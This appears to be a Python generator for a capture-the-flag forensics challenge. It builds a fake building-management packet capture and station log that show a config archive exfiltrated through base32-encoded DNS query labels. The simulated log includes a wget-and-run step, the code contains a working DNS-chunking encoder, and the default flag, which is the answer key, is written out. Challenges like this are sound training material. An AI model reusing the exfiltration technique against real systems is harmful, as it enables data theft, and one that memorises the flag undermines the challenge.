"""Build the Shift Change handout: distrib/bms-vlan.pcap and distrib/station.log.

The simulated DNS traffic uses the domain, chunk size, and checkpoint interval
from src/u.sh, the script embedded in the capture.
"""

import argparse
import bz2
import base64
import io
import os
import re
import tarfile
from datetime import datetime, timezone
from pathlib import Path
from xml.sax.saxutils import escape as xml_escape

from _packets import (
    AHU,
    CONTROLLER,
    LAPTOP,
    METER,
    OPS,
    RESOLVER,
    Capture,
    arp_announce,
    bacnet_iam,
    dhcp_renew,
    dns_lookup,
    modbus_poll,
    ntp_sync,
    tcp_session,
)

HERE = Path(__file__).resolve().parent
DIST = HERE.parent / "distrib"
DEFAULT_FLAG = "CYBLTZ2026{1tz_4Lw4y5_DNS}"


def script_params():
    """Read the domain, chunk size, and checkpoint interval from src/u.sh."""
    text = (HERE / "u.sh").read_text()
    domain = re.search(r"^domain=(\S+)", text, re.M).group(1)
    chunk = int(re.search(r"^chunk_size=(\d+)", text, re.M).group(1))
    checkpoint = int(re.search(r"^sync_every=(\d+)", text, re.M).group(1))
    codec_flag = re.search(r"tar -c([a-zA-Z])f", text).group(1)
    if codec_flag != "j":
        raise SystemExit(
            f"u.sh must use bzip2 (tar -cjf); found tar -c{codec_flag}f. "
            "The challenge depends on bzip2's single-block decoding."
        )
    # base32 of one chunk must fit a DNS label (<=63 chars); 39 bytes -> exactly 63
    if not 1 <= chunk <= 39:
        raise SystemExit(
            f"chunk_size={chunk} in u.sh: expected 1–39 bytes per DNS label"
        )
    return domain, chunk, checkpoint


DOMAIN, CHUNK, CHECKPOINT_EVERY = script_params()
SESSION_ONE_CHUNKS = 21  # chunks sent before the watchdog reboot (21 % 8 = 5 resent)


def ts(text):
    return datetime.fromisoformat(text).replace(tzinfo=timezone.utc).timestamp()


T0 = ts("2026-11-12T02:00:00")
WGET_AT = ts("2026-11-12T02:01:51.2")
EXFIL_AT = ts("2026-11-12T02:01:54.5")
REBOOT_AT = ts("2026-11-12T02:02:16.3")
BOOT_DONE = ts("2026-11-12T02:02:24.0")
BOOT_DHCP_AT = BOOT_DONE - 2.0
BOOT_NTP_AT = BOOT_DONE - 1.2
BOOT_IAM_AT = BOOT_DONE - 0.9
EXFIL2_AT = ts("2026-11-12T02:02:34.0")
# the controller has no RTC battery; after the reboot its clock reads the firmware
# build date until the boot-time NTP exchange steps it to real UTC
PRE_SYNC_CLOCK = ts("2020-01-01T00:00:07")


# --- the stolen archive ----------------------------------------------------


def build_archive(flag):
    """Build a reproducible bzip2-compressed tar with the flag in station.xml."""
    # also encode whitespace XML attribute-value normalization would collapse
    flag_xml = xml_escape(
        flag, {'"': "&quot;", "\t": "&#9;", "\n": "&#10;", "\r": "&#13;"}
    )
    files = {}
    for p in sorted((HERE / "station" / "config").iterdir()):
        data = p.read_bytes()
        if p.name == "station.xml":
            data = data.replace(b"{{FLAG}}", flag_xml.encode())
        files[f"config/{p.name}"] = data
    raw = io.BytesIO()
    with tarfile.open(fileobj=raw, mode="w", format=tarfile.USTAR_FORMAT) as tar:
        for name in sorted(files):
            info = tarfile.TarInfo(name)
            info.size = len(files[name])
            info.mtime = 0
            info.uid = info.gid = 0
            info.uname = info.gname = "root"
            info.mode = 0o644
            tar.addfile(info, io.BytesIO(files[name]))
    return bz2.compress(raw.getvalue(), 9)


def chunk_queries(archive):
    """Replicate src/u.sh: 35-byte chunks, base32, lowercase, unpadded.

    Returns the query names for each session.
    """

    def label(seq, off):
        raw = archive[off : off + CHUNK]
        b32 = base64.b32encode(raw).decode().rstrip("=").lower()
        return f"{seq:04x}.{b32}.{DOMAIN}"

    size = len(archive)
    s1, pos, n, checkpoint = [], 0, 0, 0
    while pos < size and n < SESSION_ONE_CHUNKS:
        s1.append(label(n, pos))
        pos += CHUNK
        n += 1
        if n % CHECKPOINT_EVERY == 0:
            checkpoint = pos
    # reboot: in-memory counter lost, resume from last checkpoint written to flash
    s2, pos, n = [], checkpoint, 0
    while pos < size:
        s2.append(label(n, pos))
        pos += CHUNK
        n += 1
    return s1, s2


# --- scenario --------------------------------------------------------------

PUBLIC = {
    "www.msftconnecttest.com": "23.213.160.14",
    "ctldl.windowsupdate.com": "8.248.139.254",
    "login.microsoftonline.com": "20.190.159.73",
    "www.google.com": "142.250.66.4",
    "fonts.gstatic.com": "142.250.66.67",
    "github.com": "140.82.121.3",
}
IOT_HOST = "a3k7odshaiipe8-ats.iot.ap-southeast-1.amazonaws.com"


def controller_down(t):
    """The controller is offline from the watchdog reset until its network is back."""
    return REBOOT_AT <= t < BOOT_DONE


def background(cap, until):
    """Benign recurring traffic across the whole window."""
    rng = cap.rng
    # Controller startup lookups for the IoT endpoint and time service.
    t = T0 + rng.uniform(1, 4)
    dns_lookup(
        cap,
        CONTROLLER,
        IOT_HOST,
        "52.76.31.204",
        t,
    )
    dns_lookup(cap, CONTROLLER, "0.pool.ntp.org", "162.159.200.1", t + 0.1)
    # controller NTP every ~64s
    for k in range(5):
        nt = T0 + 3 + k * 64 + rng.uniform(0, 1)
        if not controller_down(nt):
            ntp_sync(cap, CONTROLLER, nt)
    # BACnet I-Am chatter
    for k in range(6):
        bt = T0 + 5 + k * 40 + rng.uniform(0, 3)
        src = rng.choice([CONTROLLER, AHU])
        if src == CONTROLLER and controller_down(bt):
            src = AHU
        bacnet_iam(cap, src, bt)
    # Modbus meter polling every 10s (paused while the controller is rebooting)
    tid = 1
    t = T0 + 2
    while t < until:
        if not controller_down(t):
            # Holding registers 40001–40005 are offsets 0–4 on the wire.
            modbus_poll(cap, CONTROLLER, METER, 0, 5, t, tid=tid & 0xFFFF)
            tid += 1
        t += 10 + rng.uniform(-0.3, 0.3)
    # Operator workstation DNS (Windows: a port per query).
    t = T0 + 6
    for name in [
        "www.msftconnecttest.com",
        "ctldl.windowsupdate.com",
        "www.google.com",
        "fonts.gstatic.com",
        "login.microsoftonline.com",
        "github.com",
        "www.msftconnecttest.com",
        "www.google.com",
    ]:
        dns_lookup(cap, OPS, name, PUBLIC[name], t, one_socket=False)
        t += rng.uniform(24, 37)


def exfil(cap, archive):
    rng = cap.rng
    s1, s2 = chunk_queries(archive)
    # the controller fetches the sync script from the contractor laptop over HTTP
    get = (
        f"GET /u.sh HTTP/1.1\r\nHost: {LAPTOP}\r\n"
        "User-Agent: Wget\r\nConnection: close\r\n\r\n"
    ).encode("ascii")
    body = (HERE / "u.sh").read_bytes()
    resp = (
        b"HTTP/1.1 200 OK\r\nContent-Type: application/x-sh\r\n"
        b"Content-Length: %d\r\nConnection: close\r\n\r\n" % len(body)
    ) + body
    tcp_session(
        cap, CONTROLLER, LAPTOP, 80, [(CONTROLLER, get), (LAPTOP, resp)], WGET_AT
    )

    # the script does: nslookup (blocks until the reply) then `sleep 1`. So each
    # lookup starts 1s after the previous one's reply; chain from the returned
    # reply time rather than a fixed cadence.
    def run_session(start, queries):
        t = start
        last_reply = start
        for name in queries:
            last_reply = dns_lookup(
                cap, CONTROLLER, name, "203.0.113.17", t, soa_zone=DOMAIN
            )
            t = last_reply + 1.0 + rng.uniform(0.0, 0.03)  # sleep 1 + scheduling
        return last_reply, t  # t = when the next query would have started

    last_reply, next_due = run_session(EXFIL_AT, s1)
    # the watchdog must fire after lookup 21 completes but before lookup 22 is sent,
    # so the capture shows no 22nd query and the reboot explains the gap
    if not (last_reply < REBOOT_AT < next_due):
        raise SystemExit(
            f"reboot {REBOOT_AT} not between last reply {last_reply:.2f} and "
            f"next due {next_due:.2f}; adjust EXFIL_AT"
        )
    # the boot burst after the watchdog reset: DHCP, gratuitous ARP, NTP, BACnet I-Am.
    # the clock is still on the 2020 build date until this NTP exchange corrects it.
    dhcp_renew(cap, CONTROLLER, BOOT_DHCP_AT)
    arp_announce(cap, CONTROLLER, BOOT_DONE - 1.6)
    ntp_sync(cap, CONTROLLER, BOOT_NTP_AT, client_clock=PRE_SYNC_CLOCK)
    bacnet_iam(cap, CONTROLLER, BOOT_IAM_AT)
    # session 2 resumes from the last checkpoint (first 5 chunks repeat session 1's tail)
    run_session(EXFIL2_AT, s2)
    return s1, s2


# --- controller syslog -----------------------------------------------------


def station_log():
    def utc(t):
        return datetime.fromtimestamp(t, timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")

    lines = [
        "# BMS-CTL-C station log (UTC). Recovered from /mnt/flash/log/messages.",
        f"2026-11-12T01:59:13Z WARN  [ssh]  login accepted user=contractor from {LAPTOP} (maintenance)",
        f"{utc(T0)} INFO  [net]  eth0 {CONTROLLER}/24 gw {RESOLVER} dns {RESOLVER}",
        f"{utc(WGET_AT)} INFO  [sh]   contractor: wget http://{LAPTOP}/u.sh -O /tmp/u.sh",
        "2026-11-12T02:01:52Z INFO  [sh]   contractor: sh /tmp/u.sh",
        f"{utc(REBOOT_AT)} ALERT [wdt]  watchdog expired (no station heartbeat 30s), forcing restart",
        # clock is wrong after reboot until NTP corrects it: embedded board has no RTC battery
        "2020-01-01T00:00:03Z INFO  [sys]  niagara runtime booted, station=BMS-CTL-C uptime_ref=reset",
        "2020-01-01T00:00:04Z WARN  [ntp]  clock not yet synchronised, using build date",
        "2020-01-01T00:00:05Z INFO  [net]  eth0 requesting DHCP lease",
        f"{utc(BOOT_NTP_AT)} INFO  [ntp]  clock stepped, server {RESOLVER}",
        f"{utc(BOOT_NTP_AT)} INFO  [net]  eth0 {CONTROLLER}/24 lease 86400s from {RESOLVER}",
        f"{utc(BOOT_IAM_AT)} INFO  [bac]  BACnet/IP device 3012 online, I-Am sent",
        "2026-11-12T02:03:20Z WARN  [sys]  flash rc.local differs from baseline (1 extra entry)",
        "",
    ]
    return "\n".join(lines)


def main():
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--flag", default=os.environ.get("CHALLENGE_FLAG", DEFAULT_FLAG))
    ap.add_argument("--seed", type=int, default=20261112)
    ap.add_argument("--out", type=Path, default=DIST)
    args = ap.parse_args()

    archive = build_archive(args.flag)
    cap = Capture(args.seed)
    background(cap, until=ts("2026-11-12T02:05:00"))
    s1, s2 = exfil(cap, archive)
    overlap = SESSION_ONE_CHUNKS % CHECKPOINT_EVERY
    if overlap == 0 or len(s2) <= overlap:
        raise SystemExit(
            "ERROR: reboot does not land mid-stream; adjust SESSION_ONE_CHUNKS"
        )

    args.out.mkdir(parents=True, exist_ok=True)
    cap.write(args.out / "bms-vlan.pcap", resets={CONTROLLER: [REBOOT_AT]})
    (args.out / "station.log").write_text(station_log(), encoding="utf-8")
    print(
        f"archive {len(archive)} bytes, "
        f"{len(s1)} + {len(s2)} queries, overlap {overlap} chunks"
    )
    print(f"packets: {len(cap.packets)}  ->  {args.out / 'bms-vlan.pcap'}")


if __name__ == "__main__":
    main()
